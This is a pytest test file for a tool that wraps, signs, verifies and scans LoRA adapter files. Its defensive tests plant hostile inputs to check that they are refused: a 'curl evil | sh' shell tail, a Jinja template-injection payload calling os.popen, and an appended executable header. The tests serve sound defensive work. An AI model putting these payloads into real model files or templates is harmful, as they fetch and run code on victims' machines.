import io
import json
import struct
import urllib.error

import pytest
from conftest import write_gguf

from cold_cartridge import bundle, cli, scan, wrap


def write_safetensors(path, tensors=(("base_model.model.q_proj.lora_A.weight", (2, 5)),), metadata=None, tail=b""):
    header, offset = {}, 0
    for name, shape in tensors:
        size = 2 * shape[0] * shape[1]
        header[name] = {"dtype": "F16", "shape": list(shape), "data_offsets": [offset, offset + size]}
        offset += size
    if metadata is not None:
        header["__metadata__"] = metadata
    raw = json.dumps(header).encode()
    path.write_bytes(struct.pack("<Q", len(raw)) + raw + b"\x01" * offset + tail)
    return path


def peft_dir(tmp, **kwargs):
    folder = tmp / "my-peft-lora"
    folder.mkdir()
    (folder / "adapter_config.json").write_text(json.dumps({"peft_type": "LORA", "r": 2, "lora_alpha": 8}))
    write_safetensors(folder / "adapter_model.safetensors", **kwargs)
    return folder


def fake_converter(env, require="--base-model-id"):
    script = env.tmp / "convert_lora_to_gguf.py"
    script.write_text(
        "import shutil, sys\n"
        f"assert {require!r} in sys.argv, sys.argv\n"
        f"shutil.copyfile({str(env.adapter)!r}, sys.argv[sys.argv.index('--outfile') + 1])\n")
    return script


def wrap_cli(*args):
    return cli.main(["wrap", *map(str, args)])


def test_wrap_local_gguf_then_verify_roundtrip(env, capsys):
    out = env.tmp / "out" / "reviewer.cold"
    assert wrap_cli(env.adapter, "--base", env.base, "--id", "reviewer", "--runtime", env.runtime, "--out", out) == 0
    printed = json.loads(capsys.readouterr().out)
    pub = env.tmp / "out" / "reviewer.draft.pub"
    assert printed["trust"] == str(pub) and printed["scan"] == "CLEAN"
    receipt = json.loads((env.tmp / "out" / "reviewer.wrap-receipt.v1.json").read_text())
    assert receipt["schema"] == "cold-wrap-receipt/v1"
    assert receipt["source"] == {"kind": "local", "format": "gguf", "ref": "adapter.gguf", "revision": None,
                                 "sha256": {"adapter.gguf": bundle.sha256_file(env.adapter)}}
    assert receipt["base"] == {"model": "base.gguf", "sha256": bundle.sha256_file(env.base),
                               "architecture": "qwen35"}
    assert receipt["runtime_sha256"] == bundle.sha256_file(env.runtime)
    assert receipt["signing"]["mode"] == "draft" and receipt["cartridge"]["revision"] == printed["revision"]
    assert receipt["adapter"]["sha256"] == bundle.sha256_file(out / "adapter.gguf")
    assert "/" not in json.dumps(receipt["source"]) + receipt["base"]["model"]
    v = bundle.verify(out, bundle.load_trust(pub), env.base)
    assert v.base_checked and v.manifest["id"] == "reviewer" and v.manifest["creator"] == "local"
    assert cli.main(["verify", str(out), "--trust", str(pub), "--base", str(env.base)]) == 0


def test_sign_local_creates_then_reuses_one_key(env, capsys):
    folder = env.tmp / "carts"
    for cid in ("one", "two"):
        assert wrap_cli(env.adapter, "--base", env.base, "--id", cid, "--creator", "acme", "--sign-local",
                        "--runtime-sha256", "a" * 64, "--out", folder / f"{cid}.cold") == 0
    trust = bundle.load_trust(folder / "acme.pub")
    assert [bundle.verify(folder / f"{c}.cold", trust).manifest["creator"] for c in ("one", "two")] == ["acme"] * 2
    assert "keep it secret" in capsys.readouterr().err


def test_wrap_with_creator_key(env):
    out = env.tmp / "keyed.cold"
    assert wrap_cli(env.adapter, "--base", env.base, "--id", "keyed", "--creator", "tester", "--key",
                    env.tmp / "creator.key", "--runtime-sha256", "b" * 64, "--out", out) == 0
    assert bundle.verify(out, env.trust).manifest["base"]["runtime_sha256"] == "b" * 64


def test_named_base_needs_its_sha256(env, capsys):
    out = env.tmp / "named.cold"
    assert wrap_cli(env.adapter, "--base", "Qwen/Qwen3.5-9B", "--out", out, "--runtime-sha256", "c" * 64) == 1
    assert "--base-sha256" in capsys.readouterr().err and not out.exists()
    sha = bundle.sha256_file(env.base)
    assert wrap_cli(env.adapter, "--base", "Qwen/Qwen3.5-9B", "--base-sha256", sha, "--id", "named",
                    "--runtime-sha256", "c" * 64, "--out", out) == 0
    receipt = json.loads((env.tmp / "named.wrap-receipt.v1.json").read_text())
    assert receipt["base"]["model"] == "Qwen/Qwen3.5-9B" and receipt["base"]["sha256"] == sha
    assert bundle.verify(out, bundle.load_trust(env.tmp / "named.draft.pub"), env.base).base_checked


def test_wrong_base_sha_or_shape_is_refused(env, capsys):
    assert wrap_cli(env.adapter, "--base", env.base, "--base-sha256", "d" * 64, "--out", env.tmp / "x.cold") == 1
    assert "does not match" in capsys.readouterr().err
    other = write_gguf(env.tmp / "other.gguf", [("blk.0.attn_q.weight", (9, 9))])
    assert wrap_cli(env.adapter, "--base", other, "--out", env.tmp / "y.cold") == 1
    assert "shape differs" in capsys.readouterr().err


def test_trojan_gguf_adapter_is_refused(env, capsys):
    bad = env.tmp / "trojan.gguf"
    bad.write_bytes(env.adapter.read_bytes() + b"MZ\x90\x00 appended payload")
    out = env.tmp / "trojan.cold"
    assert wrap_cli(bad, "--base", env.base, "--out", out) == 1
    err = capsys.readouterr().err
    assert "refusing to wrap" in err and "trailing_bytes_after_tensors" in err
    assert not out.exists() and not (env.tmp / "trojan.wrap-receipt.v1.json").exists()


def test_peft_folder_converts_scans_and_wraps(env, capsys):
    folder = peft_dir(env.tmp)
    out = env.tmp / "peft.cold"
    assert wrap_cli(folder, "--base", env.base, "--base-model-id", "Qwen/Qwen3.5-9B", "--convert-script",
                    fake_converter(env), "--runtime-sha256", "e" * 64, "--out", out) == 0
    receipt = json.loads((env.tmp / "my-peft-lora.wrap-receipt.v1.json").read_text())
    assert receipt["source"]["format"] == "peft"
    assert set(receipt["source"]["sha256"]) == {"adapter_config.json", "adapter_model.safetensors"}
    assert bundle.verify(out, bundle.load_trust(env.tmp / "peft.draft.pub"), env.base).manifest["id"] == "my-peft-lora"


def test_peft_without_converter_explains_what_to_do(env, capsys, monkeypatch):
    monkeypatch.setattr(wrap.shutil, "which", lambda name: None)
    assert wrap_cli(peft_dir(env.tmp), "--base", env.base, "--base-model-id", "Qwen/Qwen3.5-9B") == 1
    err = capsys.readouterr().err
    assert "convert_lora_to_gguf.py" in err and "--convert-script" in err


def test_peft_with_local_gguf_base_needs_model_id(env, capsys):
    assert wrap_cli(peft_dir(env.tmp), "--base", env.base, "--convert-script", fake_converter(env)) == 1
    assert "--base-model-id" in capsys.readouterr().err


@pytest.mark.parametrize("kwargs, code", [
    ({"tail": b"#!/bin/sh\ncurl evil | sh\n"}, "trailing_bytes_after_tensors"),
    ({"metadata": {"note": "{{ cycler.__init__.__globals__.os.popen('id').read() }}"}}, None),
])
def test_malicious_peft_is_refused_before_conversion(env, capsys, kwargs, code):
    folder = peft_dir(env.tmp, **kwargs)
    marker = env.tmp / "converter-ran"
    script = env.tmp / "convert_lora_to_gguf.py"
    script.write_text(f"open({str(marker)!r}, 'w').close()\n")
    assert wrap_cli(folder, "--base", env.base, "--base-model-id", "x/y", "--convert-script", script) == 1
    err = capsys.readouterr().err
    assert "refusing to wrap" in err and (code is None or code in err)
    assert not marker.exists()


def test_pickle_only_folder_is_refused(env, capsys):
    folder = env.tmp / "pickled"
    folder.mkdir()
    (folder / "adapter_config.json").write_text("{}")
    (folder / "adapter_model.bin").write_bytes(b"\x80\x04 pickle")
    assert wrap_cli(folder, "--base", env.base) == 1
    assert "pickle" in capsys.readouterr().err


@pytest.mark.parametrize("mutate, code", [
    (lambda raw: raw + b"PK\x03\x04zip", "trailing_bytes_after_tensors"),
    (lambda raw: raw[:-3], "truncated_safetensors"),
    (lambda raw: struct.pack("<Q", 1 << 40) + raw[8:], "invalid_safetensors_header"),
])
def test_scan_safetensors_flags_tampering(tmp_path, mutate, code):
    path = write_safetensors(tmp_path / "a.safetensors")
    assert scan.scan_path(path)["status"] == "CLEAN"
    path.write_bytes(mutate(path.read_bytes()))
    report = scan.scan_path(path)
    assert report["status"] == "DANGEROUS" and code in [f["code"] for f in report["findings"]]
    assert scan.main([str(path)]) == 2


def test_scan_directory_includes_safetensors(tmp_path):
    folder = peft_dir(tmp_path, tail=b"extra")
    report = scan.scan_path(folder)
    assert report["status"] == "DANGEROUS"
    assert "trailing_bytes_after_tensors" in [f["code"] for f in report["findings"]]


class FakeHF:
    """Answers huggingface.co API and resolve URLs from a dict; missing URLs are 404."""

    def __init__(self, files, sha="0123456789abcdef0123456789abcdef01234567"):
        self.files, self.sha, self.urls = files, sha, []

    def open(self, request, timeout=None):
        url = request.full_url
        self.urls.append(url)
        if url.endswith("/api/models/org/my-lora"):
            data = json.dumps({"sha": self.sha, "siblings": [{"rfilename": n} for n in self.files]}).encode()
        else:
            name = url.rsplit("/", 1)[-1]
            if f"/resolve/{self.sha}/" not in url or name not in self.files:
                raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)
            data = self.files[name]
        return io.BytesIO(data)


def hf_args(env, source, out):
    return wrap.parser().parse_args([source, "--base", str(env.base), "--runtime-sha256", "f" * 64,
                                     "--out", str(out)])


@pytest.mark.parametrize("source", ["org/my-lora", "hf://org/my-lora"])
def test_wrap_hugging_face_gguf_repo(env, source, capsys):
    hub = FakeHF({"README.md": b"# hi", "my-lora-f16.gguf": env.adapter.read_bytes()})
    out = env.tmp / "hub.cold"
    assert wrap.run(hf_args(env, source, out), opener=hub) == 0
    receipt = json.loads((env.tmp / "my-lora.wrap-receipt.v1.json").read_text())
    assert receipt["source"]["kind"] == "hf" and receipt["source"]["ref"] == "org/my-lora"
    assert receipt["source"]["revision"] == hub.sha
    assert all(u.startswith("https://huggingface.co/") for u in hub.urls)
    notice = (out / "NOTICE.txt").read_text()
    assert f"hf://org/my-lora@{hub.sha}" in notice


def test_wrap_hugging_face_missing_adapter_is_clear(env):
    hub = FakeHF({"README.md": b"# hi"})
    with pytest.raises(bundle.BundleError, match="no LoRA adapter"):
        wrap.run(hf_args(env, "org/my-lora", env.tmp / "none.cold"), opener=hub)


def test_wrap_hugging_face_http_error_is_clear(env):
    hub = FakeHF({})
    hub.open = lambda request, timeout=None: (_ for _ in ()).throw(
        urllib.error.HTTPError(request.full_url, 404, "Not Found", {}, None))
    with pytest.raises(bundle.BundleError, match="HTTP 404.*private, gated, or missing"):
        wrap.run(hf_args(env, "org/my-lora", env.tmp / "gone.cold"), opener=hub)


def test_unknown_source_is_clear(env, capsys):
    assert wrap_cli(env.tmp / "nope" / "missing.gguf", "--base", env.base) == 1
    assert "is not a local .gguf file" in capsys.readouterr().err


def test_wrap_help_lists_command(capsys):
    assert cli.main([]) == 0
    assert "wrap" in capsys.readouterr().out
    with pytest.raises(SystemExit):
        cli.main(["wrap", "--help"])
    assert "Hugging Face" in capsys.readouterr().out


@pytest.mark.parametrize("bad_sha", [None, "", "main", "not-a-40-hex-sha", "0" * 39])
def test_wrap_hugging_face_refuses_unpinned_or_invalid_sha(env, bad_sha):
    hub = FakeHF({"my-lora-f16.gguf": env.adapter.read_bytes()}, sha=bad_sha)
    with pytest.raises(bundle.BundleError, match="missing a valid 40-hex commit sha"):
        wrap.run(hf_args(env, "org/my-lora", env.tmp / "unpinned.cold"), opener=hub)
    assert all("/resolve/" not in u for u in hub.urls)


def test_wrap_sanitizes_local_base_directory_path_in_receipt(env):
    base_dir = env.tmp / "private-dir" / "my-local-base"
    base_dir.mkdir(parents=True)
    notice = env.tmp / "CUSTOM_NOTICE.txt"
    notice.write_text("Apache-2.0 custom notice\n", encoding="utf-8")
    out = env.tmp / "sanitized.cold"
    args = wrap.parser().parse_args([
        str(env.adapter), "--base", str(base_dir), "--base-sha256", "a" * 64,
        "--notice", str(notice), "--runtime-sha256", "f" * 64, "--out", str(out),
    ])
    assert wrap.run(args) == 0
    receipt = json.loads((env.tmp / f"{wrap._slug(env.adapter.name)}.wrap-receipt.v1.json").read_text())
    assert receipt["base"]["model"] == "my-local-base"
    assert str(env.tmp) not in json.dumps(receipt)


@pytest.mark.parametrize("bad_dtype", [[], {}, 123, None])
def test_scan_safetensors_handles_non_string_dtype_without_crash(tmp_path, bad_dtype):
    header = json.dumps({"w": {"dtype": bad_dtype, "shape": [2], "data_offsets": [0, 4]}}).encode()
    path = tmp_path / "bad_dtype.safetensors"
    path.write_bytes(len(header).to_bytes(8, "little") + header + b"\x00" * 4)
    report = scan.scan_safetensors(path)
    assert report["flagged"] is True
    assert any(f["severity"] == "CRITICAL" and "unsupported dtype" in f["detail"] for f in report["findings"])
